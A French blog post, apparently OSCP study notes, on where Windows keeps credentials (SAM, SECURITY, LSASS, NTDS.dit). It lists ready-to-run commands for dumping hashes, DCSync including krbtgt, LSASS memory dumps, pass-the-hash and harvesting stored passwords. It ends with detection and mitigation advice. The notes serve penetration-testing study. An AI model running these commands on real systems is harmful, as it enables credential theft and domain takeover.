---
lang: fr
title: "Où Windows garde les identifiants : SAM, LSASS et NTDS"
permalink: /posts/where-windows-keeps-credentials/
date: 2026-12-27 09:50:00 +0100
categories: [OSCP Notes, Passwords]
tags: [oscp, windows, credentials, active-directory]
description: "Ce que contient chaque stockage, les droits nécessaires pour le lire, et ce qu'on peut vraiment faire de ce qui en sort."
---

## Quand l'utiliser

Après avoir obtenu des droits d'administrateur local sur une machine Windows, ou des droits de domaine qui permettent la réplication. La dernière section ne demande aucun privilège et passe en premier avec un simple compte standard.

## Commandes rapides

Depuis votre machine, avec un compte administrateur :

```bash
nxc smb 10.10.10.10 -u admin -H <NT_HASH> --local-auth --sam
nxc smb 10.10.10.10 -u admin -H <NT_HASH> --local-auth --lsa
impacket-secretsdump corp.local/admin:'password'@10.10.10.10
```

Depuis un shell sur la cible, enregistrez les ruches du registre :

```bat
reg.exe save hklm\sam C:\Windows\Temp\sam.save
reg.exe save hklm\system C:\Windows\Temp\system.save
reg.exe save hklm\security C:\Windows\Temp\security.save
```

Lisez-les ensuite hors ligne :

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

## Comment ça marche

| Stockage | Contient | Droits nécessaires |
|---|---|---|
| `SAM` + `SYSTEM` | hashs NT des comptes **locaux** | administrateur local |
| `SECURITY` + `SYSTEM` | mots de passe de services, compte machine, connexions de domaine en cache | administrateur local |
| Mémoire de `LSASS` | secrets des comptes **connectés en ce moment** | administrateur avec `SeDebugPrivilege` |
| `NTDS.dit` | hashs de **tous les comptes du domaine** | droits de réplication, ou administrateur d'un contrôleur de domaine |

`SYSTEM` apparaît deux fois car il contient la clé qui déchiffre les deux autres.

### Ce qu'on peut faire de chaque résultat

| Résultat | Pass-the-hash | Cassage |
|---|---|---|
| Hash NT | oui | oui, rapide |
| DCC2, connexion en cache | **non** | oui, mais lent |
| Mot de passe de service (`_SC_...`) | déjà en clair | inutile |
| Compte machine (`HOST$`) | oui | non, il est aléatoire |

### Le domaine

Avec des droits de réplication, inutile de toucher au disque du contrôleur : l'outil demande les données comme le ferait un autre contrôleur (DCSync).

```bash
impacket-secretsdump -just-dc-ntlm corp.local/admin:'password'@dc01.corp.local
impacket-secretsdump -just-dc-user krbtgt corp.local/admin:'password'@dc01.corp.local
```

### LSASS

```bat
procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

```bash
pypykatz lsa minidump lsass.dmp
```

C'est le processus le plus surveillé de Windows. Tout antivirus moderne réagit à cette copie, et la protection LSA ou Credential Guard peuvent la bloquer ou ne rien laisser d'utile. Essayez d'abord le registre.

### Sans droits d'administrateur

```bat
cmdkey /list
dir /a %APPDATA%\Microsoft\Credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
findstr /si /m "password" C:\inetpub\*.config C:\Users\*.txt C:\Users\*.ps1
```

Si `cmdkey` liste un compte enregistré, `runas /savecred /user:CORP\admin cmd.exe` l'utilise sans demander le mot de passe.

## Erreurs fréquentes

- **Un administrateur local valide, mais accès refusé.** Par le réseau, l'UAC filtre les administrateurs locaux autres que le compte intégré (RID 500), sauf si `LocalAccountTokenFilterPolicy` est défini. Les comptes de domaine ne sont pas concernés.
- **Oublier `--local-auth`.** Sans cette option, le nom est cherché dans le domaine.
- **Prendre `aad3b435b51404eeaad3b435b51404ee` pour un mot de passe.** C'est le hash LM vide. Seule la seconde partie compte.
- **Laisser des copies des ruches sur le disque.** Supprimez-les, et notez leur emplacement.

## Détection et atténuation

- Utiliser Windows LAPS pour que chaque machine ait son propre mot de passe d'administrateur local : une extraction n'ouvre plus les autres.
- Ne pas se connecter aux postes avec des comptes administrateurs du domaine. Placer ces comptes dans `Protected Users`.
- Activer la protection LSA et Credential Guard.
- Alerter sur `reg save` de ces ruches, sur l'accès à `lsass.exe` (événement Sysmon 10), et sur l'événement 4662 avec des droits de réplication depuis autre chose qu'un contrôleur de domaine.

## Références

- [Windows LAPS (Microsoft)](https://learn.microsoft.com/windows-server/identity/laps/laps-overview)
- [Credential Guard (Microsoft)](https://learn.microsoft.com/windows/security/identity-protection/credential-guard/)
- [MITRE ATT&CK T1003 : OS Credential Dumping](https://attack.mitre.org/techniques/T1003/)
